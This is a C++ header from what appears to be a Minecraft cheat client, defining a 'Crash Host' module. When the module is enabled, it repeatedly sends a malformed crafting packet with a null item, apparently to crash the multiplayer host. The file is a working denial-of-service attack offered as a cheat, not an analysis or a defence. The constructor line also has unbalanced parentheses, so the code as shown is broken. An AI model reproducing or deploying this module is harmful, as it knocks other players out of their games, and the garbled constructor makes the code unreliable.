#pragma once

#include <OpenDiamondConfig.h>
#include <libs/mc/mc.h>
#include <utils/kernel.hpp>

#include "../../../../widget/MCModuleWidget.h"

class MCCrashHost : public MCModuleWidget
{

public:
    MCCrashHost(OpenDBaseForm *parent)
        : MCModuleWidget(parent, "OPEND_CHEAT_CRASH_HOST"), OPEN_D_MESSAGE_NULL), OPEN_D_MESSAGE_NULL, false)
    {
    }

    inline void moduleBackground() override
    {
        mc::Minecraft *minecraft = mc::Minecraft::GetInstance();
        if (!minecraft)
            return;
        mc_boost::shared_ptr<mc::MultiplayerLocalPlayer> me = minecraft->thePlayer;
        if (!me)
            return;
        mc::ClientPacketListener *listener = me->packetListener;
        if (!listener)
            return;

        if (!isChangeEnable())
            return;
        if (isEnable())
        {
            mc_boost::shared_ptr<mc::Packet> craft(mc::CraftItemPacket::__ct(nullptr, 0x0, 0, 0));
            listener->send(craft);
            craft->deletePacket();
        }
    }
};